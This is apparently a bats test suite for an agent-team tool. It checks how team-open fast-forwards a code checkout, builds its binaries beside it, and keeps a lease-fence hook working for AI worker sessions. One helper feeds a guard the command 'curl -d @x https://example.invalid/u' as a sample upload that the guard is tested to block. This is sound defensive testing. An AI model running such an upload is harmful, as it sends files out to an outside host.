#!/usr/bin/env bats
# The code checkout's follow (follow_code in bin/lib/code-follow.sh) as team-open runs it: the
# project's primary checkout is the code checkout team-open runs from, whose target/release holds
# binaries current at its head, each running the tests' own; a hooked command is the settings'
# PreToolUse lease fence (bin/team guard fence) on a harmless Bash call, run on those binaries;
# cargo is the logging stub, which writes the three binaries in the directory it runs in.

load helpers/common

setup() {
  sandbox
  upstream=$BATS_TEST_TMPDIR/upstream
  local origin=$BATS_TEST_TMPDIR/origin/proj.git
  git init -q --bare -b dev "$origin"
  git clone -q "$origin" "$upstream" 2>/dev/null
  git -C "${upstream:?}" checkout -q -B dev
  mkdir -p "$upstream/crates/teamd/src"
  printf '.scratch/\ntarget/\n' >"$upstream/.gitignore"
  echo 'fn main() {}' >"$upstream/crates/teamd/src/main.rs"
  push_code "chore: start the code"
  git clone -q "$origin" "$HOME/agent-team"
  code_checkout "$HOME/agent-team"
  code=$CODE_CHECKOUT
  # The build's own script is tracked, so a commit to come holds the one that builds it; the
  # checkout's untracked copy gives way to it.
  mkdir -p "$upstream/bin/lib"
  cp "$REPO_ROOT/bin/lib/teamd.sh" "$upstream/bin/lib/teamd.sh"
  push_code "build: the build"
  rm -f "${code:?}/bin/lib/teamd.sh"
  git -C "${code:?}" pull -q --ff-only origin dev

  cat >"$TEAM_HOME/projects.toml" <<'TOML'
[proj]
repo = "owner/proj"
path = "agent-team"
base = "dev"
delivery = "direct-pr"
merge_method = "merge"
required_checks = []
task_dir = ".scratch/task"
docs = []
toolkits = []

[proj.pool]
provider = "git"
slots = ["slots/proj/1", "slots/proj/2"]
TOML
  scan_values_empty
  discord_stub 1563000000000000001

  stub_command uname
  stub_reply uname Linux
  fake_service_managers
  stub_command cargo
  stub_script cargo <<'SH'
if [[ -e $STUB_FIXTURES/during-build.sh ]]; then
  bash "$STUB_FIXTURES/during-build.sh"
fi
if [[ -e $STUB_FIXTURES/cargo-fails ]]; then
  echo "error: could not compile \`teamd\` (bin \"teamd\") due to 1 previous error" >&2
  exit 101
fi
mkdir -p target/release
for binary in teamd team door-discord; do
  printf '#!/bin/sh\nexec "%s" "$@"\n' "$TEAM_CLI_FOR_TESTS" >"target/release/$binary"
  chmod +x "target/release/$binary"
done
SH
  (cd "${code:?}" && bash "$STUB_FIXTURES/cargo.sh")
}

# Commit what <upstream> holds as <subject> and push it to origin's dev: push_code <subject>
push_code() {
  git -C "${upstream:?}" add -A
  git -C "${upstream:?}" commit -q -m "$1"
  git -C "${upstream:?}" push -q origin dev
}

# origin's dev moves on by a commit that changes <path>; prints its sha: advance <path>
advance() {
  mkdir -p "$(dirname "$upstream/$1")"
  echo "// moved on" >>"$upstream/$1"
  push_code "feat: change $1"
  git -C "${upstream:?}" rev-parse HEAD
}

# The fence hook on a harmless Bash call, as a worker's session runs it: on the code checkout's
# own team, never the tests' prebuilt one.
hooked() {
  run --separate-stderr env -u TEAM_CLI "${code:?}/bin/team" guard fence \
    <<<'{"tool_name": "Bash", "tool_input": {"command": "ls"}}'
}

# command-guard's refusal of an upload in the code checkout, whose words are bin/lib/outbound.py's:
# upload_refused <words the refusal holds>
upload_refused() {
  run_bin -2 --separate-stderr hooks/command-guard \
    <<<'{"tool_name": "Bash", "tool_input": {"command": "curl -d @x https://example.invalid/u"}}'
  assert_contains "$stderr" "Blocked by command-guard: $1 to a host outside the team's own"
}

@test "after team-open fast-forwards the code checkout to a commit that changes the sources, the next hooked command is allowed" {
  hooked
  assert_equal "$status $stderr" "0 "
  local ahead
  ahead=$(advance crates/teamd/src/main.rs)
  run_bin -0 --separate-stderr team-open proj feature feat late "Late"
  assert_equal "$(git -C "${code:?}" rev-parse HEAD)" "$ahead"
  hooked
  assert_equal "$status $stderr" "0 "
}

# Shell text that runs the fence hook as hooked does, keeping its exit and stderr in
# $BATS_TEST_TMPDIR/<name>.status and .err: hooked_into <name>
hooked_into() {
  cat <<SH
status=0
env -u TEAM_CLI "$code/bin/team" guard fence 2>"$BATS_TEST_TMPDIR/$1.err" \\
  <<<'{"tool_name": "Bash", "tool_input": {"command": "ls"}}' || status=\$?
echo "\$status" >"$BATS_TEST_TMPDIR/$1.status"
SH
}

# What the hook hooked_into <name> ran said: its exit, then its stderr.
hook_said() {
  echo "$(<"$BATS_TEST_TMPDIR/$1.status") $(<"$BATS_TEST_TMPDIR/$1.err")"
}

@test "a command hooked while the new commit's binaries build is allowed: they are built beside the checkout, before it moves" {
  local before ahead
  before=$(git -C "${code:?}" rev-parse HEAD)
  ahead=$(advance crates/teamd/src/main.rs)
  {
    echo "git -C \"$code\" rev-parse HEAD >\"$BATS_TEST_TMPDIR/head-during\"; pwd >>\"$BATS_TEST_TMPDIR/built-in\""
    hooked_into during
  } >"$STUB_FIXTURES/during-build.sh"
  run_bin -0 --separate-stderr team-open proj feature feat late "Late"
  assert_equal "$(hook_said during)" "0 "
  assert_equal "$(<"$BATS_TEST_TMPDIR/head-during")" "$before"
  # One build, of the commit to come, and none in the checkout once it moved.
  assert_equal "$(<"$BATS_TEST_TMPDIR/built-in")" "$code/target/next"
  assert_contains "$stderr" "team-open: the primary checkout $code: dev fast-forwarded to ${ahead:0:7}
team-open: teamd built at ${ahead:0:7}
team-open: teamd installed and started as agent-team-teamd
team-open: door-discord installed and started as agent-team-door-discord"
  assert_equal "$(git -C "${code:?}" status --porcelain)" ""
}

@test "a command hooked as the checkout moves, its binaries not yet in place, waits for them and is allowed" {
  advance crates/teamd/src/main.rs >/dev/null
  # git runs post-merge with the sources written and the old binaries still there.
  {
    echo '#!/usr/bin/env bash'
    echo "bash -c 'source \"$code/bin/lib/teamd.sh\" && teamd_stale' >\"$BATS_TEST_TMPDIR/stale-then\""
    echo '('
    hooked_into moving
    echo ') >/dev/null 2>&1 3>&- &'
    echo 'sleep 1'
  } >"$code/.git/hooks/post-merge"
  chmod +x "$code/.git/hooks/post-merge"
  run_bin -0 --separate-stderr team-open proj feature feat late "Late"
  assert_equal "$(<"$BATS_TEST_TMPDIR/stale-then")" "target/release/teamd is older than crates/teamd/src"
  local tick
  for ((tick = 0; tick < 100; tick++)); do
    [[ ! -s $BATS_TEST_TMPDIR/moving.status ]] || break
    pause 0.1
  done
  assert_equal "$(hook_said moving)" "0 "
}

@test "binaries built from the commit are not put in place over a local change to a source, which they lack" {
  local ahead
  ahead=$(advance crates/teamd/src/main.rs)
  git -C "${code:?}" fetch -q origin
  # As team-resume's fast-forward allows: a local change that is not in the way.
  echo 'fn local() {}' >"$code/crates/teamd/src/local.rs"
  run -0 bash -c 'source "$1/bin/lib/teamd.sh" && teamd_prebuild "$2" && teamd_move "$2" 1' _ "$code" "$ahead"
  assert_equal "$(git -C "${code:?}" rev-parse HEAD)" "$ahead"
  hooked
  assert_equal "$status" 2
  assert_contains "$stderr" "team is stale: target/release/team is older than crates"
}

@test "an index lock a killed run left in target/next does not stop the build before the move" {
  advance crates/teamd/src/main.rs >/dev/null
  mkdir -p "$code/target"
  : >"$code/target/next.index.lock"
  echo "pwd >>\"$BATS_TEST_TMPDIR/built-in\"" >"$STUB_FIXTURES/during-build.sh"
  run_bin -0 --separate-stderr team-open proj feature feat late "Late"
  assert_equal "$(<"$BATS_TEST_TMPDIR/built-in")" "$code/target/next"
}

@test "a source edited while the new binaries are put in place is newer than they are" {
  local ahead real
  ahead=$(advance crates/teamd/src/main.rs)
  git -C "${code:?}" fetch -q origin
  real=$(command -v cp)
  # An edit after the move's look for local changes, before the team binary arrives.
  cat >"$BATS_TEST_TMPDIR/stubs/cp" <<SH
#!/usr/bin/env bash
if [[ \${!#} == */target/release/.team.next ]]; then
  sleep 0.1
  echo '// edited' >>"$code/crates/teamd/src/main.rs"
  sleep 0.1
fi
exec "$real" "\$@"
SH
  chmod +x "$BATS_TEST_TMPDIR/stubs/cp"
  run -0 bash -c 'source "$1/bin/lib/teamd.sh" && teamd_prebuild "$2" && teamd_move "$2" 1' _ "$code" "$ahead"
  hooked
  assert_equal "$status" 2
  assert_contains "$stderr" "team is stale: target/release/team is older than crates/teamd/src/main.rs"
}

@test "a follow that changes no build source builds nothing, and hooked commands go on" {
  local ahead
  ahead=$(advance README.md)
  run_bin -0 --separate-stderr team-open proj feature feat late "Late"
  assert_equal "$(git -C "${code:?}" rev-parse HEAD)" "$ahead"
  assert_equal "$(stub_calls cargo)" ""
  # No ensure ran, which writes teamd's unit.
  [[ $stderr != *"teamd built"* && ! -e $code/target/next && ! -e $HOME/.config/systemd/user/agent-team-teamd.service ]]
  hooked
  assert_equal "$status $stderr" "0 "
}

# The Python modules of the code checkout's bin/lib that have a compiled file, one name a compiled
# file, in order: compiled_modules
compiled_modules() {
  local file
  for file in "$code"/bin/lib/__pycache__/*.pyc; do
    [[ -e $file ]] || continue
    file=${file##*/}
    echo "${file%%.*}"
  done
}

@test "a follow that moves the checkout leaves one compiled file for each of bin/lib's Python modules, which git does not show; one that moves nothing compiles nothing" {
  # git shows the checkout's untracked bin/, and ignores in it what the repository's own file says.
  # The checkout the tests run from may hold compiled files of its own, which the copy brought.
  rm -rf "${code:?}/bin/lib/__pycache__"
  cp "$REPO_ROOT/.gitignore" "$upstream/.gitignore"
  : >"$code/.git/info/exclude"
  advance README.md >/dev/null
  git -C "${code:?}" pull -q --ff-only origin dev
  local shown modules
  shown=$(git -C "${code:?}" status --porcelain --untracked-files=all)
  assert_contains "$shown" "?? bin/lib/command_rules.py"
  modules=$(cd "$code/bin/lib" && printf '%s\n' *.py | sed 's/\.py$//')
  advance README.md >/dev/null
  run_bin -0 --separate-stderr team-open proj feature feat late "Late"
  assert_equal "$(stub_calls cargo)" ""
  assert_equal "$(compiled_modules)" "$modules"
  [[ $stderr != *compile* ]]
  assert_equal "$(git -C "${code:?}" status --porcelain --untracked-files=all)" "$shown"

  rm -r "${code:?}/bin/lib/__pycache__"
  run_bin -0 --separate-stderr team-open proj feature feat later "Later"
  assert_equal "$(compiled_modules)" ""
  # As team-merge follows, which builds what is not current though nothing moved.
  # shellcheck disable=SC2016 # Bash the child runs
  run -0 --separate-stderr bash -c 'source "$1/bin/lib/team.sh" && source "$1/bin/lib/code-follow.sh" && follow_code always true' \
    team-merge "$code"
  assert_contains "$stderr" "team-merge: teamd built at"
  assert_equal "$(compiled_modules)" ""
}

@test "a follow whose modules do not compile says so on one line and goes on: its other lines, its exit and the modules that do compile are as before" {
  local ahead
  printf 'def broken(:\n' >"$code/bin/lib/broken.py"
  ahead=$(advance crates/teamd/src/main.rs)
  run_bin -0 --separate-stderr team-open proj feature feat late "Late"
  assert_contains "$stderr" "team-open: the primary checkout $code: dev fast-forwarded to ${ahead:0:7}
team-open: the guards' modules did not compile: SyntaxError: invalid syntax; they compile at each call
team-open: teamd built at ${ahead:0:7}
team-open: teamd installed and started as agent-team-teamd
team-open: door-discord installed and started as agent-team-door-discord"
  assert_contains "$(compiled_modules)" "outbound"
  [[ $(compiled_modules) != *broken* ]]

  # With no Python to compile them, as without a compile.
  fails_on_call python3
  ahead=$(advance README.md)
  # shellcheck disable=SC2016 # Bash the child runs
  run -0 --separate-stderr bash -c 'source "$1/bin/lib/team.sh" && source "$1/bin/lib/code-follow.sh" &&
    follow_code moved git -C "$1" pull -q --ff-only origin dev' team-open "$code"
  assert_equal "$stderr" "team-open: the guards' modules did not compile: python3 said nothing; they compile at each call"
  assert_equal "$(git -C "${code:?}" rev-parse HEAD)" "$ahead"
}

@test "a guard decides by its module's source: the next follow replaces a compiled file of other code with the source's time and size, and a source changed after it is read" {
  local module=$code/bin/lib/outbound.py other=$BATS_TEST_TMPDIR/other.py
  sed 's/an upload to a host/an UPLOAD to a host/' "$module" >"$other"
  touch -r "$module" "$other"
  assert_equal "$(stat -c '%s %Y' "$other")" "$(stat -c '%s %Y' "$module")"
  python3 -I -c 'import importlib.util, py_compile, sys
py_compile.compile(sys.argv[1], cfile=importlib.util.cache_from_source(sys.argv[2]),
                   invalidation_mode=py_compile.PycInvalidationMode.TIMESTAMP)' "$other" "$module"
  # Python takes it for the source's.
  upload_refused "an UPLOAD"
  advance README.md >/dev/null
  run_bin -0 --separate-stderr team-open proj feature feat late "Late"
  upload_refused "an upload"

  # The shared hard link is replaced, never written through.
  mv -f "$other" "$module"
  upload_refused "an UPLOAD"
}

@test "a commit that does not build moves the checkout, says so, and its stale or missing binary is still refused" {
  local ahead
  ahead=$(advance crates/teamd/src/main.rs)
  touch "$STUB_FIXTURES/cargo-fails"
  run_bin -0 --separate-stderr team-open proj feature feat late "Late"
  assert_equal "$(git -C "${code:?}" rev-parse HEAD)" "$ahead"
  assert_contains "$stderr" "team-open: cannot build teamd: error: could not compile \`teamd\` (bin \"teamd\") due to 1 previous error; the log: $code/target/teamd-build.log; run cargo build --release --locked --bin teamd in $code; the next append builds it"
  hooked
  assert_equal "$status" 2
  assert_contains "$stderr" "team guard fence cannot run team (team is stale: target/release/team is older than crates/teamd/src;"
  rm "$code/target/release/team"
  hooked
  assert_equal "$status" 2
  assert_contains "$stderr" "team guard fence cannot run team (team is stale: target/release/team is not built;"
}

@test "a team-open whose follow ensures teamd moves the current lists' asks and owes into requests, then adopts a left waiting.json, once" {
  mkdir -p "$TEAM_HOME/tasks"
  local ask="ask T3 which way | https://discord.com/channels/1/2/3 | review 2026-12-11 | added 2026-12-08T10:00:00Z" id
  id=$(printf '%s' "$ask" | sha256sum | cut -c1-6)
  printf '%s\n' "# Current items" "- $ask" >"$TEAM_HOME/tasks/current.md"
  jq -nc --arg key "note $id" '{schema: "team-waiting/1", items: [{n: 4, key: $key, line: "- **4** T3 which way"}],
    withdrawn: [], owed: [], posted: null}' >"$TEAM_HOME/waiting.json"
  printf 'ledger.jsonl.lock\n' >>"$TEAM_HOME/.gitignore"
  make_team_home >/dev/null
  advance crates/teamd/src/main.rs >/dev/null
  run_bin -0 --separate-stderr team-open proj feature feat late "Late"
  assert_contains "$stderr" "team-open: door-discord installed and started as agent-team-door-discord
team-open: the current lists' asks and owes moved into requests
team-open: the inbox adopted waiting.json's numbers"
  assert_equal "$(<"$TEAM_HOME/tasks/current.md")" "# Current items"
  [[ ! -e $TEAM_HOME/waiting.json ]]
  run_bin -0 team inbox --item 4
  assert_equal "$output" "note T3 $id"
  # Once: the next follow that ensures teamd finds neither.
  advance crates/teamd/src/main.rs >/dev/null
  run_bin -0 --separate-stderr team-open proj feature feat later "Later"
  assert_contains "$stderr" "team-open: teamd built at"
  [[ $stderr != *requests* && $stderr != *adopt* ]]
}

@test "while another run holds the code checkout's lock, team-open leaves the checkout, saying so, with the follow due" {
  local before ahead lock=$HOME/.local/state/agent-team/merge/code-follow.lock held
  before=$(git -C "${code:?}" rev-parse HEAD)
  ahead=$(advance crates/teamd/src/main.rs)
  mkdir -p "${lock%/*}"
  # Shared, as a team-merge holds it from its start.
  exec {held}>>"$lock"
  flock -s "$held"
  run_bin -0 --separate-stderr team-open proj feature feat late "Late"
  exec {held}>&-
  assert_equal "$(git -C "${code:?}" rev-parse HEAD)" "$before"
  assert_contains "$stderr" "team-open: the primary checkout $code is left as it is: another run holds $lock, and the follow is due as a team-merge ends"
  assert_equal "$(<"${lock%/*}/code-follow-due")" dev
  assert_equal "$(stub_calls cargo)" ""
  run_bin -0 --separate-stderr team-open proj feature feat later "Later"
  assert_equal "$(git -C "${code:?}" rev-parse HEAD)" "$ahead"
  [[ ! -e ${lock%/*}/code-follow-due ]]
}

@test "a code checkout's lock that cannot be opened leaves the checkout, saying so, and team-open goes on" {
  local before lock=$HOME/.local/state/agent-team/merge/code-follow.lock
  before=$(git -C "${code:?}" rev-parse HEAD)
  advance crates/teamd/src/main.rs >/dev/null
  mkdir -p "$lock"
  run_bin -0 --separate-stderr team-open proj feature feat late "Late"
  assert_equal "$(git -C "${code:?}" rev-parse HEAD)" "$before"
  assert_contains "$stderr" "team-open: the primary checkout $code is left as it is: cannot open the lock $lock"
  assert_equal "$(stub_calls cargo)" ""
}
